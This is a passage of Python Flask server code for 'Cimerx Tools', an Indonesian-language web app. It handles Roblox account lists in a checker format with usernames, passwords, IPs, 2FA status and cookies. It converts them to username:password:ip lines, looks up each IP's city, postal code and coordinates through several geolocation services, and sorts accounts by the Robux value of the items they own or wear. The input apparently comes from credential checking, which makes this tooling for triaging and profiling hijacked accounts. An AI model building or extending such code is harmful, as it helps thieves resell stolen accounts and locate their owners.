                job["berobux_accs"].append(entry)
            elif entry["found"]:
                job["free_accs"].append(entry)
            else:
                job["error_accs"].append(entry)
            job["done"] = idx + 1

        socketio.emit("ava_update", {
            "job_id": job_id, "done": idx + 1, "total": total, "entry": entry
        })

    with _ava_jobs_lock:
        job["status"] = "done"
    socketio.emit("ava_done", {
        "job_id":        job_id,
        "total":         total,
        "berobux_count": len(job.get("berobux_accs", [])),
        "free_count":    len(job.get("free_accs", [])),
        "error_count":   len(job.get("error_accs", [])),
    })

@app.route("/api/ava/debug/<int:asset_id>")
@login_required
def api_ava_debug(asset_id):
    out = {}

    # 1. Economy v2 via _get_econ_one (dengan rate limiter + retry)
    try:
        p = _get_econ_one(asset_id)
        out["economy_v2"] = p
        out["economy_v2_status"] = "used_rate_limiter"
    except Exception as e:
        out["economy_v2_err"] = str(e)

    # 2. Economy v1 resale
    try:
        r = _rq.get(f"https://economy.roblox.com/v1/assets/{asset_id}/resale-data", timeout=8, verify=False)
        out["economy_resale_status"] = r.status_code
        out["economy_resale"] = r.json()
    except Exception as e:
        out["economy_resale_err"] = str(e)

    # 3. Catalog search by assetId keyword
    try:
        r = _rq.get(f"https://catalog.roblox.com/v1/search/items?keyword={asset_id}&limit=5", timeout=8, verify=False)
        out["cat_search_status"] = r.status_code
        out["cat_search"] = r.json()
    except Exception as e:
        out["cat_search_err"] = str(e)

    # 4. Catalog POST with CSRF token
    try:
        csrf_r = _rq.post("https://auth.roblox.com/v2/logout", timeout=5, verify=False)
        csrf = csrf_r.headers.get("x-csrf-token", "")
        out["csrf_obtained"] = bool(csrf)
        if csrf:
            body = {"items": [{"itemType": "Asset", "id": asset_id}]}
            r = _rq.post("https://catalog.roblox.com/v1/catalog/items/details",
                         json=body, headers={"x-csrf-token": csrf}, timeout=15, verify=False)
            out["catalog_csrf_status"] = r.status_code
            out["catalog_csrf"] = r.json()
    except Exception as e:
        out["catalog_csrf_err"] = str(e)

    # 5. develop.roblox.com
    try:
        r = _rq.get(f"https://develop.roblox.com/v1/assets?assetIds={asset_id}", timeout=8, verify=False)
        out["develop_status"] = r.status_code
        out["develop"] = r.json()
    except Exception as e:
        out["develop_err"] = str(e)

    return jsonify(out)

@app.route("/api/ava/start", methods=["POST"])
@login_required
def api_ava_start():
    if "file" not in request.files:
        return jsonify({"error": "Tidak ada file"}), 400
    content = request.files["file"].read().decode("utf-8", errors="ignore")
    usernames = _parse_usernames_only(content.splitlines())
    if not usernames:
        return jsonify({"error": "Tidak ada username valid di file"}), 400
    job_id = str(uuid.uuid4())[:8]
    with _ava_jobs_lock:
        _ava_jobs[job_id] = {"status": "starting", "stop": False}
    threading.Thread(target=_run_ava_job, args=(job_id, usernames), daemon=True).start()
    return jsonify({"job_id": job_id, "total": len(usernames)})

@app.route("/api/ava/stop/<job_id>", methods=["POST"])
@login_required
def api_ava_stop(job_id):
    job = _ava_jobs.get(job_id)
    if job:
        job["stop"] = True
    return jsonify({"ok": True})

@app.route("/api/ava/download/<job_id>/<dl_type>")
@login_required
def api_ava_download(job_id, dl_type):
    job = _ava_jobs.get(job_id)
    if not job or job.get("status") != "done":
        return jsonify({"error": "Job belum selesai"}), 404
    ts = datetime.now().strftime("%d/%m/%Y %H:%M")
    lines = []
    if dl_type == "berobux":
        lines.append(f"Cimerx Tools — Avatar Checker — BEROBUX")
        lines.append(f"Tanggal: {ts}\n{'='*50}")
        for acc in job.get("berobux_accs", []):
            rbx_items = [i for i in acc["items"] if i["is_berobux"]]
            lines.append(f"\nUsername : {acc['username']}")
            lines.append(f"Total R$ : {acc['total_robux']} Robux")
            lines.append(f"Items    : {acc['berobux_count']} berobux")
            for it in rbx_items:
                tag = " [LIMITED]" if it["is_limited"] else f" ({it['price']} R$)"
                lines.append(f"  💰 {it['name']}{tag}")
            lines.append("-" * 40)
    elif dl_type == "free":
        lines.append(f"Cimerx Tools — Avatar Checker — GRATIS")
        lines.append(f"Tanggal: {ts}\n{'='*50}")
        for acc in job.get("free_accs", []):
            lines.append(f"\nUsername : {acc['username']}")
            lines.append(f"Items    : {', '.join(i['name'] for i in acc['items']) or '-'}")
            lines.append("-" * 40)
    elif dl_type == "summary":
        results = job.get("results", [])
        total_r  = sum(a["total_robux"] for a in results)
        total_bi = sum(a["berobux_count"] for a in results)
        lines.append(f"Cimerx Tools — Avatar Summary")
        lines.append(f"Tanggal : {ts}\n{'='*50}")
        lines.append(f"Dicek           : {len(results)} akun")
        lines.append(f"Ada Berobux     : {len(job.get('berobux_accs',[]))} akun")
        lines.append(f"Gratis Semua    : {len(job.get('free_accs',[]))} akun")
        lines.append(f"Tidak Ditemukan : {len(job.get('error_accs',[]))} akun")
        lines.append(f"Total Item Rbx  : {total_bi} item")
        lines.append(f"Total Robux     : {total_r} R$\n{'='*50}")
        lines.append("\nDETAIL PER AKUN:")
        for acc in results:
            if not acc["found"]:
                lines.append(f"  ❌ {acc['username']} — tidak ditemukan")
                continue
            lines.append(f"\n  👤 {acc['username']}  |  {acc['berobux_count']} berobux  |  {acc['total_robux']} R$")
            for it in acc["items"]:
                prefix = "💰" if it["is_berobux"] else "🆓"
                tag = " [LIMITED]" if it["is_limited"] else (f" ({it['price']} R$)" if it["price"] > 0 else "")
                lines.append(f"      {prefix} {it['name']}{tag}")
    else:
        return jsonify({"error": "Tipe tidak valid"}), 400
    buf = io.BytesIO("\n".join(lines).encode("utf-8"))
    return send_file(buf, as_attachment=True,
                     download_name=f"ava_{dl_type}_{job_id}.txt", mimetype="text/plain")


# ══════════════════════════════════════════════════════════════
#  FORMAT CONVERTER  (user:pass:ip normalizer)
# ══════════════════════════════════════════════════════════════

def _cv_clean_start(line: str) -> str:
    return re.sub(r'^\s*\d+[\.\)\-\s]\s*', '', line).strip()

def _cv_clean_username(u: str) -> str:
    c = re.sub(r'\d+', '', u)
    c = re.sub(r'\s+', '', c).strip('._-')
    return c if c else u

def convert_to_upip(content: str):
    results, stats = [], {"total": 0, "username_changed": 0, "no_ip": 0, "line_cleaned": 0}
    lines = content.strip().split('\n')

    # Kata kunci metadata yang harus di-skip saat parsing baris
    _SKIP_KEYS = {"tanggal","total","status","2fa","uid","robux","premium",
                  "method","usn","pw","ip","username","password","ip address",
                  "likali","ceker","ayam","cimerx","checker","date","time"}

    def _is_separator(s):
        return len(s) > 5 and all(c in '─━=—-─ ' for c in s)

    # Jika format hasil checker (ada USN : dan PW :), parse langsung sebagai block
    if re.search(r'^\s*USN\s*:', content, re.IGNORECASE | re.MULTILINE) and \
       re.search(r'^\s*PW\s*:', content, re.IGNORECASE | re.MULTILINE):
        username = password = ip = None
        def _flush_checker():
            nonlocal username, password, ip
            if username and password:
                if not ip: ip = '0.0.0.0'; stats["no_ip"] += 1
                results.append(f"{username}:{password}:{ip}")
                stats["total"] += 1
            username = password = ip = None
        for line in lines:
            line = line.strip()
            if not line or _is_separator(line): continue
            bl = line.lower()
            val = line.split(':', 1)[1].strip() if ':' in line else ''
            if re.match(r'^usn\s*:', bl):
                _flush_checker()
                c = _cv_clean_username(val)
                if c != val: stats["username_changed"] += 1
                username = c
            elif re.match(r'^pw\s*:', bl):
                password = val
            elif re.match(r'^ip\s*:', bl):
                ip = val.split()[0] if val else '0.0.0.0'
            # Skip semua metadata lainnya (STATUS, 2FA, #1, header, dll)
        _flush_checker()
        return results, stats

    for line in lines:
        line = line.strip()
        if not line or _is_separator(line):
            continue
        orig = line
        line = _cv_clean_start(line)
        if line != orig:
            stats["line_cleaned"] += 1
        if not line:
            continue

        # Skip baris metadata checker / header yang bukan akun
        if ':' in line:
            key = line.split(':', 1)[0].strip().lower()
            if key in _SKIP_KEYS:
                continue

        username = password = ip = None

        # Butuh minimal 2 titik dua (format U:P:IP)
        if line.count(':') >= 2:
            parts = line.split(':')
            if len(parts) >= 3:
                raw = parts[0].strip()
                clean = _cv_clean_username(raw)
                if clean != raw:
                    stats["username_changed"] += 1
                username = clean
                password = parts[1].strip()
                ip = parts[2].strip()
            elif len(parts) == 2:
                raw = parts[0].strip()
                clean = _cv_clean_username(raw)
                if clean != raw:
                    stats["username_changed"] += 1
                username = clean
                password = parts[1].strip()
                ip = "0.0.0.0"
                stats["no_ip"] += 1
        else:
            continue

        if username and password:
            if not ip:
                ip = "0.0.0.0"
                stats["no_ip"] += 1
            results.append(f"{username}:{password}:{ip}")
            stats["total"] += 1

    # Fallback: block format  (Username: / Password: / IP Address:)
    if not results:
        for block in re.split(r'\n\s*\n', content.strip()):
            username = password = ip = None
            for bline in block.strip().split('\n'):
                bline = _cv_clean_start(bline.strip())
                bl = bline.lower()
                if 'username:' in bl:
                    raw = bline.split(':', 1)[1].strip()
                    c = _cv_clean_username(raw)
                    if c != raw: stats["username_changed"] += 1
                    username = c
                elif 'password:' in bl:
                    password = bline.split(':', 1)[1].strip()
                elif ('ip address:' in bl or 'ip:' in bl):
                    ip = bline.split(':', 1)[1].strip()
                elif bline.count(':') >= 2:
                    parts = bline.split(':')
                    raw = parts[0].strip()
                    c = _cv_clean_username(raw)
                    if c != raw: stats["username_changed"] += 1
                    username, password, ip = c, parts[1].strip(), parts[2].strip()
            if username and password:
                if not ip: ip = '0.0.0.0'; stats["no_ip"] += 1
                results.append(f"{username}:{password}:{ip}")
                stats["total"] += 1

    return results, stats


@app.route("/api/convert", methods=["POST"])
@login_required
def api_convert():
    text = ""
    f = request.files.get("file")
    if f:
        text = f.read().decode("utf-8", errors="ignore")
    else:
        text = request.form.get("text", "")
    if not text.strip():
        return jsonify({"error": "Tidak ada data"}), 400
    results, stats = convert_to_upip(text)
    if not results:
        return jsonify({"error": "Tidak ada akun yang berhasil diconvert"}), 400
    return jsonify({"converted": "\n".join(results), "stats": stats, "count": len(results)})


# ── IP Info ─────────────────────────────────────────────────────────────────

def _parse_cimerx_entries(text: str) -> list:
    """Parse entries from Cimerx Tools format. Returns list of dicts."""
    entries = []
    # Split by separator line (──── or ====)
    blocks = re.split(r'─{10,}', text)
    for block in blocks:
        block = block.strip()
        if not block:
            continue
        # Must have at least USN or IP
        if not re.search(r'USN\s*:', block, re.I) and not re.search(r'IP\s*:', block, re.I):
            continue
        entry = {}
        for line in block.splitlines():
            line = line.strip()
            if not line:
                continue
            # Match KEY : VALUE
            m = re.match(r'^(USN|PW|IP|2FA|STATUS|COOKIE|METHOD|MSG)\s*:\s*(.+)$', line, re.I)
            if m:
                entry[m.group(1).upper()] = m.group(2).strip()
            # Match #N header
            elif re.match(r'^#\d+', line):
                entry['_num'] = line
        if entry:
            entries.append(entry)
    return entries



def _ip_clean(v) -> str:
    return str(v).strip() if v and str(v).strip() not in ("", "None", "null") else "-"

def _ip_country(cc, name) -> str:
    if cc and name:
        return f"{cc} | {name}"
    return cc or name or "-"

# ── Individual source functions ───────────────────────────────────────────────
def _ipsrc_ipapi(ip: str, hdrs: dict):
    r = _rq.get(f"https://ipapi.co/{ip}/json/", timeout=5,
                headers={**hdrs, "Accept": "application/json"})
    if r.status_code != 200: return None
    d = r.json()
    if d.get("error"): return None
    return {
        "city":    _ip_clean(d.get("city")),
        "region":  _ip_clean(d.get("region")),
        "country": _ip_country(d.get("country_code"), d.get("country_name")),
        "postal":  _ip_clean(d.get("postal")),
        "asn":     _ip_clean(d.get("asn")),
        "org":     _ip_clean(d.get("org")),
        "isp":     _ip_clean(d.get("org")),
        "lat":     _ip_clean(d.get("latitude")),
        "lon":     _ip_clean(d.get("longitude")),
    }

def _ipsrc_ipapi2(ip: str, hdrs: dict):
    r = _rq.get(f"http://ip-api.com/json/{ip}", timeout=5,
                params={"fields": "status,city,regionName,country,countryCode,zip,as,org,lat,lon,isp"})
    if r.status_code != 200: return None
    d = r.json()
    if d.get("status") != "success": return None
    raw_as = d.get("as", "") or ""
    return {
        "city":    _ip_clean(d.get("city")),
        "region":  _ip_clean(d.get("regionName")),
        "country": _ip_country(d.get("countryCode"), d.get("country")),
        "postal":  _ip_clean(d.get("zip")),
        "asn":     raw_as.split()[0] if raw_as else "-",
        "org":     _ip_clean(d.get("org")),
        "isp":     _ip_clean(d.get("isp")),
        "lat":     _ip_clean(d.get("lat")),
        "lon":     _ip_clean(d.get("lon")),
    }

def _ipsrc_ipwhois(ip: str, hdrs: dict):
    r = _rq.get(f"https://ipwhois.app/json/{ip}", timeout=5, headers=hdrs)
    if r.status_code != 200: return None
    d = r.json()
    if not d.get("success"): return None
    return {
        "city":    _ip_clean(d.get("city")),
        "region":  _ip_clean(d.get("region")),
        "country": _ip_country(d.get("country_code"), d.get("country")),
        "postal":  "-",
        "asn":     _ip_clean(d.get("asn")),
        "org":     _ip_clean(d.get("org")),
        "isp":     _ip_clean(d.get("isp")),
        "lat":     _ip_clean(d.get("latitude")),
        "lon":     _ip_clean(d.get("longitude")),
    }

def _ipsrc_iplocation(ip: str, hdrs: dict):
    r = _rq.get(f"https://iplocation.io/ip/{ip}", timeout=6, headers=hdrs)
    if r.status_code != 200: return None
    html = r.text
    # Try Next.js __NEXT_DATA__ JSON blob first
    m = re.search(r'<script[^>]+id=["\']__NEXT_DATA__["\'][^>]*>(.*?)</script>', html, re.DOTALL)
    if m:
        try:
            nd = json.loads(m.group(1))
            # Walk common paths
            for path in [
                ["props","pageProps","ipData"],
                ["props","pageProps","result"],
                ["props","pageProps","data"],
                ["props","pageProps"],
            ]:
                d = nd
                for k in path:
                    d = d.get(k, {}) if isinstance(d, dict) else {}
                if d and isinstance(d, dict):
                    city = (_ip_clean(d.get("city_name") or d.get("city") or d.get("cityName")))
                    if city and city != "-":
                        cc   = _ip_clean(d.get("country_code") or d.get("countryCode") or d.get("country_code2"))
                        name = _ip_clean(d.get("country_name") or d.get("country") or d.get("countryName"))
                        return {
                            "city":    city,
                            "region":  _ip_clean(d.get("region_name") or d.get("stateProv") or d.get("region") or d.get("state")),
                            "country": _ip_country(cc, name),
                            "postal":  _ip_clean(d.get("zip_code") or d.get("zipCode") or d.get("postal")),
                            "asn":     _ip_clean(d.get("as_number") or d.get("asn") or d.get("as")),
                            "org":     _ip_clean(d.get("organization") or d.get("org")),
                            "isp":     _ip_clean(d.get("isp")),
                            "lat":     _ip_clean(d.get("latitude")),
                            "lon":     _ip_clean(d.get("longitude")),
                        }
        except Exception:
            pass
    # Fallback: regex on HTML for common patterns like "City</span><span>Tegal"
    def _span(label):
        m2 = re.search(label + r'[^<]*</[^>]+>\s*<[^>]+>([^<]+)<', html, re.IGNORECASE)
        return m2.group(1).strip() if m2 else "-"
    city = _span("City")
    if city and city != "-":
        return {
            "city":    city,
            "region":  _span("State") or _span("Region"),
            "country": _span("Country"),
            "postal":  _span("Postal"),
            "asn":     _span("AS Number") or _span("ASN"),
            "org":     _span("Organization") or _span("Org"),
            "isp":     _span("ISP"),
            "lat":     _span("Latitude"),
            "lon":     _span("Longitude"),
        }
    return None

def _ipsrc_domainesia(ip: str, hdrs: dict):
    try:
        r = _rq.post("https://www.domainesia.com/tools/check-ip/",
                     data={"ip": ip, "action": "lookup"}, timeout=6, headers=hdrs)
    except Exception:
        return None
    if r.status_code != 200:
        try:
            r = _rq.get(f"https://www.domainesia.com/tools/check-ip/?ip={ip}", timeout=6, headers=hdrs)
        except Exception:
            return None
    if r.status_code != 200: return None
    html = r.text
    def _td(label):
        m = re.search(r'<td[^>]*>\s*' + re.escape(label) + r'\s*</td>\s*<td[^>]*>(.*?)</td>',
                      html, re.IGNORECASE | re.DOTALL)
        return re.sub(r'<[^>]+>', '', m.group(1)).strip() if m else "-"
    city = _td("City")
    if not city or city == "-": return None
    cc   = _td("ISO-3166 Code")
    name = _td("Region")
    return {
        "city":    city,
        "region":  _td("State") or _td("Region"),
        "country": _ip_country(cc if len(cc) <= 3 else "", name),
        "postal":  _td("Postal Code") if _td("Postal Code").lower() != "unknown" else "-",
        "asn":     _td("AS Number"),
        "org":     _td("Organization") or _td("ISP"),
        "isp":     _td("ISP"),
        "lat":     "-",
        "lon":     "-",
    }


def _fetch_ip_info(ip: str) -> dict:
    """Parallel IP lookup: 3 fast JSON APIs in parallel, scrapers as sequential fallback only."""
    hdrs = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0"}

    # Fast JSON APIs — always run all 3 in parallel, return first success
    fast = [
        lambda _ip=ip, _h=hdrs: _ipsrc_ipapi(_ip, _h),
        lambda _ip=ip, _h=hdrs: _ipsrc_ipapi2(_ip, _h),
        lambda _ip=ip, _h=hdrs: _ipsrc_ipwhois(_ip, _h),
    ]
    with concurrent.futures.ThreadPoolExecutor(max_workers=3) as ex:
        futs = {ex.submit(fn): fn for fn in fast}
        try:
            for fut in concurrent.futures.as_completed(futs, timeout=6):
                try:
                    result = fut.result(timeout=0.1)
                    if result:
                        return result
                except Exception:
                    pass
        except concurrent.futures.TimeoutError:
            pass

    # Slow scrapers as last resort — sequential to avoid hammering
    for fn in [
        lambda _ip=ip, _h=hdrs: _ipsrc_iplocation(_ip, _h),
        lambda _ip=ip, _h=hdrs: _ipsrc_domainesia(_ip, _h),
    ]:
        try:
            result = fn()
            if result:
                return result
        except Exception:
            pass

    return {}


def _rebuild_cimerx_text(entries: list, ip_infos: dict, original_header: str) -> str:
    """Rebuild file in Cimerx Tools format with IP info inserted after IP line."""
    sep = "─" * 50
    lines = [original_header.rstrip(), ""]
    for i, e in enumerate(entries, 1):
        lines.append(sep)
        num = e.get("_num", f"#{i}")
        lines.append(num)
        for key in ("USN", "PW", "IP"):
            if key in e:
                lines.append(f"{key:<7}: {e[key]}")
                if key == "IP" and e[key] in ip_infos:
                    info = ip_infos[e[key]]
                    lines.append(f"{'CITY':<7}: {info.get('city', '-')}")
                    lines.append(f"{'REGION':<7}: {info.get('region', '-')}")
                    lines.append(f"{'COUNTRY':<7}: {info.get('country', '-')}")
                    lines.append(f"{'POSTAL':<7}: {info.get('postal', '-')}")
                    lines.append(f"{'LAT':<7}: {info.get('lat', '-')}")
                    lines.append(f"{'LON':<7}: {info.get('lon', '-')}")
                    lines.append(f"{'ASN':<7}: {info.get('asn', '-')}")
                    lines.append(f"{'ISP':<7}: {info.get('isp', '-')}")
                    lines.append(f"{'ORG':<7}: {info.get('org', '-')}")
        for key in ("2FA", "STATUS", "COOKIE", "METHOD", "MSG"):
            if key in e:
                lines.append(f"{key:<7}: {e[key]}")
        lines.append("")
    return "\n".join(lines)


@app.route("/api/ipinfo", methods=["POST"])
@login_required
def api_ipinfo():
    _code_entry = _load_codes().get(session.get("code", "").upper(), {})
    if not _has_nontrue_access(session.get("username", ""), _code_entry):
        return jsonify({"error": "Fitur IP Info Checker belum diaktifkan untuk akunmu. Hubungi admin untuk mengaktifkan."}), 403
    text = ""
    f = request.files.get("file")
    if f:
        text = f.read().decode("utf-8", errors="ignore")
    else:
        text = request.form.get("text", "")

    text = text.strip()
    if not text:
        return jsonify({"error": "Tidak ada data"}), 400

    # Validate format — must have Cimerx Tools header
    if "cimerx" not in text.lower() and "likali" not in text.lower() and "ceker ayam" not in text.lower():
        return jsonify({"error": "Format tidak dikenali. Hanya mendukung format Cimerx Tools 🐔"}), 400

    entries = _parse_cimerx_entries(text)
    if not entries:
        return jsonify({"error": "Tidak ada entry yang bisa dibaca dari file ini"}), 400

    # Extract unique IPs
    unique_ips = list({e["IP"] for e in entries if "IP" in e})
    if not unique_ips:
        return jsonify({"error": "Tidak ada IP ditemukan di file ini"}), 400

    # Fetch IP info with threading (max 5 concurrent)
    ip_infos = {}
    lock = threading.Lock()
    def _do_fetch(ip):
        info = _fetch_ip_info(ip)
        if info:
            with lock:
                ip_infos[ip] = info
        time.sleep(0.2)  # polite rate limiting

    with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
        futs = [ex.submit(_do_fetch, ip) for ip in unique_ips]
        concurrent.futures.wait(futs, timeout=60)

    # Extract original header (lines before first ─── separator)
    header_lines = []
    for line in text.splitlines():
        if line.startswith("─") or line.startswith("="):
            break
        header_lines.append(line)
    original_header = "\n".join(header_lines)

    result_text = _rebuild_cimerx_text(entries, ip_infos, original_header)

    # Return as downloadable .txt
    buf = io.BytesIO(result_text.encode("utf-8"))
    buf.seek(0)
    return send_file(buf, as_attachment=True,
                     download_name="ipinfo_result.txt",
                     mimetype="text/plain")


# ── Ava Check (Currently Wearing) ───────────────────────────────────────────

def _rbx_resolve_username(username: str):
    """Returns (user_id, display_name, acc_name) or (None, None, None)."""
    try:
        r = _rq.post(
            "https://users.roblox.com/v1/usernames/users",
            json={"usernames": [username], "excludeBannedUsers": False},
            timeout=8
        )
        if r.status_code == 200:
            data = r.json().get("data", [])
            if data:
                return data[0]["id"], data[0].get("displayName", username), data[0].get("name", username)
    except Exception:
        pass
    return None, None, None


def _rbx_avatar_assets(user_id: int) -> list:
    """Get assets currently worn from avatar API — returns list of {id, name, assetType}."""
    try:
        r = _rq.get(f"https://avatar.roblox.com/v1/users/{user_id}/avatar", timeout=8)
        if r.status_code == 200:
            return r.json().get("assets", [])
    except Exception:
        pass
    return []


def _rbx_prices_batch(asset_ids: list) -> dict:
    """Fetch prices from catalog API. Returns {id: {price, limited, unique}}."""
    if not asset_ids:
        return {}
    try:
        r = _rq.post(
            "https://catalog.roblox.com/v1/catalog/items/details",
            json={"items": [{"itemType": "Asset", "id": int(aid)} for aid in asset_ids[:50]]},
            timeout=12
        )
        if r.status_code == 200:
            out = {}
            for item in r.json().get("data", []):
                restrictions = item.get("itemRestrictions", [])
                out[item.get("id")] = {
                    "price":   item.get("price"),
                    "limited": "Limited" in restrictions or "LimitedUnique" in restrictions,
                    "unique":  "LimitedUnique" in restrictions,
                }
            return out
    except Exception:
        pass
    return {}


def _rbx_asset_thumbnails(asset_ids: list) -> dict:
    if not asset_ids:
        return {}
    out = {}
    for i in range(0, len(asset_ids), 50):
        batch = asset_ids[i:i+50]
        try:
            r = _rq.get(
                "https://thumbnails.roblox.com/v1/assets",
                params={"assetIds": ",".join(str(a) for a in batch),
                        "size": "150x150", "format": "Png"},
                timeout=10
            )
            if r.status_code == 200:
                for d in r.json().get("data", []):
                    out[d["targetId"]] = d.get("imageUrl", "")
        except Exception:
            pass
    return out


def _rbx_avatar_thumbnail(user_id: int) -> str:
    try:
        r = _rq.get(
            "https://thumbnails.roblox.com/v1/users/avatar",
            params={"userIds": user_id, "size": "420x420", "format": "Png"},
            timeout=8
        )
        if r.status_code == 200:
            data = r.json().get("data", [])
            if data:
                return data[0].get("imageUrl", "")
    except Exception:
        pass
    return ""


def _rbx_bust_thumbnail(user_id: int) -> str:
    try:
        r = _rq.get(
            "https://thumbnails.roblox.com/v1/users/avatar-bust",
            params={"userIds": user_id, "size": "420x420", "format": "Png"},
            timeout=8
        )
        if r.status_code == 200:
            data = r.json().get("data", [])
            if data:
                return data[0].get("imageUrl", "")
    except Exception:
        pass
    return ""


_avc_jobs      = {}
_avc_jobs_lock = threading.Lock()


_AVC_BATCH_SIZE = 50  # max akun per batch — split otomatis kalau lebih


def _run_avc_job(job_id: str, acc_list: list, code: str):
    job   = _avc_jobs[job_id]
    total = len(acc_list)
    ts    = datetime.now().strftime("%d/%m/%Y %H:%M")
    job.update({"status": "running", "total": total, "done": 0, "results": [], "ts": ts})
    anim_kw = ("animation", "emote")
    try:
        _run_avc_job_inner(job_id, job, acc_list, total, ts, anim_kw, code)
    except Exception as e:
        print(f"❌ _run_avc_job error: {e}")
        job["status"] = "done"
        socketio.emit("avc_done", {"job_id": job_id, "total": total, "ts": ts})
        return


def _run_avc_job_inner(job_id, job, acc_list, total, ts, anim_kw, code):

    # Beri waktu frontend set _avcJobId sebelum event pertama dikirim
    time.sleep(0.4)

    # Bagi acc_list ke batches 50 akun
    batches = [acc_list[i:i + _AVC_BATCH_SIZE] for i in range(0, total, _AVC_BATCH_SIZE)]
    n_batch = len(batches)

    results    = []
    done_total = 0
    thumb_map  = {}

    for b_idx, batch in enumerate(batches):
        if job.get("stop"):
            break
        b_size = len(batch)
        b_label = f"Batch {b_idx + 1}/{n_batch}" if n_batch > 1 else ""

        # Phase 1: resolve usernames
        prefix = f"[{b_label}] " if b_label else ""
        socketio.emit("avc_status", {
            "job_id": job_id,
            "msg": f"{prefix}Resolving {b_size} username..."
        })
        uid_map = _rbx_resolve_ids([a["username"] for a in batch])

        # Phase 2: fetch avatar + thumbnail per user (parallel)
        socketio.emit("avc_status", {
            "job_id": job_id,
            "msg": f"{prefix}Mengambil data avatar..."
        })
        raw_data  = {}
        data_lock = threading.Lock()

        def _fetch(acc):
            username = acc["username"]
            uid = uid_map.get(username.lower())
            if not uid:
                with data_lock:
                    raw_data[username.lower()] = None
                return
            # API calls di luar lock supaya semua worker jalan paralel
            avatar_url = _rbx_avatar_thumbnail(uid)
            avatar_2d  = _rbx_bust_thumbnail(uid)
            assets     = _rbx_avatar_assets(uid)
            with data_lock:
                raw_data[username.lower()] = {
                    "user_id":    uid,
                    "avatar_url": avatar_url,
                    "avatar_2d":  avatar_2d,
                    "assets":     assets,
                }

        with concurrent.futures.ThreadPoolExecutor(max_workers=6) as ex:
            concurrent.futures.wait([ex.submit(_fetch, a) for a in batch], timeout=120)

        # Phase 3: prefetch prices + thumbnails untuk semua ID unik di batch ini
        batch_ids = list({a["id"] for d in raw_data.values() if d
                          for a in d.get("assets", [])})
        if batch_ids:
            socketio.emit("avc_status", {
                "job_id": job_id,
                "msg": f"{prefix}Mengambil harga {len(batch_ids)} item..."
            })
            _rbx_prices_bulk_fast(batch_ids)
            socketio.emit("avc_status", {
                "job_id": job_id,
                "msg": f"{prefix}Mengambil thumbnail..."
            })
            for i in range(0, len(batch_ids), 50):
                thumb_map.update(_rbx_asset_thumbnails(batch_ids[i:i + 50]))

        # Phase 4: proses tiap akun di batch
        socketio.emit("avc_status", {
            "job_id": job_id,
            "msg": f"{prefix}Memproses {b_size} akun..."
        })

        for acc in batch:
            if job.get("stop"):
                break
            username = acc["username"]
            password = acc["password"]
            acc_num  = acc["num"]
            d = raw_data.get(username.lower())

            if not d:
                entry = {"username": username, "password": password, "acc_num": acc_num,
                         "error": "User tidak ditemukan"}
            else:
                uid        = d["user_id"]
                raw_assets = d.get("assets", [])
                wearing = [a for a in raw_assets
                           if not any(k in (a.get("assetType") or {}).get("name", "").lower()
                                      for k in anim_kw)]
                anims   = [a for a in raw_assets
                           if any(k in (a.get("assetType") or {}).get("name", "").lower()
                                  for k in anim_kw)]
                # Gunakan cache — tidak ada API call tambahan jika sudah di-prefetch
                prices = {aid: _price_cache[aid] for aid in
                          [a["id"] for a in raw_assets] if aid in _price_cache}
                # Fallback untuk ID yang belum di-cache (pakai bulk fast, bukan slow serial)
                missing_ids = [a["id"] for a in raw_assets if a["id"] not in prices]
                if missing_ids:
                    prices.update(_rbx_prices_bulk_fast(missing_ids))

                def _build(asset):
                    aid = asset["id"]
                    pi  = prices.get(aid, {})
                    return {
                        "id":          aid,
                        "name":        asset.get("name") or f"Asset {aid}",
                        "type":        (asset.get("assetType") or {}).get("name", ""),
                        "price":       pi.get("price"),
                        "limited":     pi.get("is_limited", False) or pi.get("limited", False),
                        "unique":      pi.get("is_lim_u", False)   or pi.get("unique", False),
                        "is_off_sale": bool(pi.get("is_off_sale", False)),
                        "thumb":       thumb_map.get(aid, ""),
                    }

                try:
                    r = _rq.post(_RBX_USERS_URL,
                                 json={"usernames": [username], "excludeBannedUsers": False},
                                 timeout=8, verify=False)
                    udata = r.json().get("data", [{}])[0] if r.status_code == 200 else {}
                except Exception:
                    udata = {}

                entry = {
                    "username":     username,
                    "password":     password,
                    "acc_num":      acc_num,
                    "display_name": udata.get("displayName", username),
                    "acc_name":     udata.get("name", username),
                    "user_id":      uid,
                    "avatar_url":   d["avatar_url"],
                    "avatar_2d":    d["avatar_2d"],
                    "items":        [_build(a) for a in wearing],
                    "animations":   [_build(a) for a in anims],
                }

            results.append(entry)
            done_total += 1
            job["done"] = done_total
            socketio.emit("avc_update", {
                "job_id": job_id, "done": done_total, "total": total, "entry": entry
            })

    job["results"] = results
    job["status"]  = "done"
    _save_ava_job(code, job_id, results, len(results))
    socketio.emit("avc_done", {"job_id": job_id, "total": total, "ts": ts})


@app.route("/api/avacheck/start", methods=["POST"])
@login_required
def api_avacheck_start():
    _code_entry = _load_codes().get(session.get("code", "").upper(), {})
    if not _has_nontrue_access(session.get("username", ""), _code_entry):
        return jsonify({"error": "Fitur Ava Check belum diaktifkan untuk akunmu. Hubungi admin untuk mengaktifkan."}), 403
    text = ""
    f = request.files.get("file")
    if f:
        text = f.read().decode("utf-8", errors="ignore")
    else:
        text = request.form.get("text", "")
    text = text.strip()
    if not text:
        return jsonify({"error": "Tidak ada data"}), 400
    if "cimerx" not in text.lower() and "likali" not in text.lower() and "ceker ayam" not in text.lower():
        return jsonify({"error": "Format tidak dikenali. Hanya mendukung format Cimerx Tools 🐔"}), 400
    entries = _parse_cimerx_entries(text)
    if not entries:
        return jsonify({"error": "Tidak ada entry yang bisa dibaca dari file ini"}), 400
    acc_list = []
    for i, e in enumerate(entries, start=1):
        usn = e.get("USN", "").strip()
        if not usn:
            continue
        m_num = re.search(r'\d+', e.get("_num", ""))
        acc_list.append({"num": int(m_num.group()) if m_num else i,
                         "username": usn, "password": e.get("PW", "")})
    if not acc_list:
        return jsonify({"error": "Tidak ada username ditemukan"}), 400
    job_id = str(uuid.uuid4())[:8]
    code   = session.get("code", "")
    with _avc_jobs_lock:
        _avc_jobs[job_id] = {"status": "starting", "stop": False}
    threading.Thread(target=_run_avc_job, args=(job_id, acc_list, code), daemon=True).start()
    return jsonify({"job_id": job_id, "total": len(acc_list)})


@app.route("/api/avacheck/stop/<job_id>", methods=["POST"])
@login_required
def api_avacheck_stop(job_id):
    job = _avc_jobs.get(job_id)
    if job:
        job["stop"] = True
    return jsonify({"ok": True})


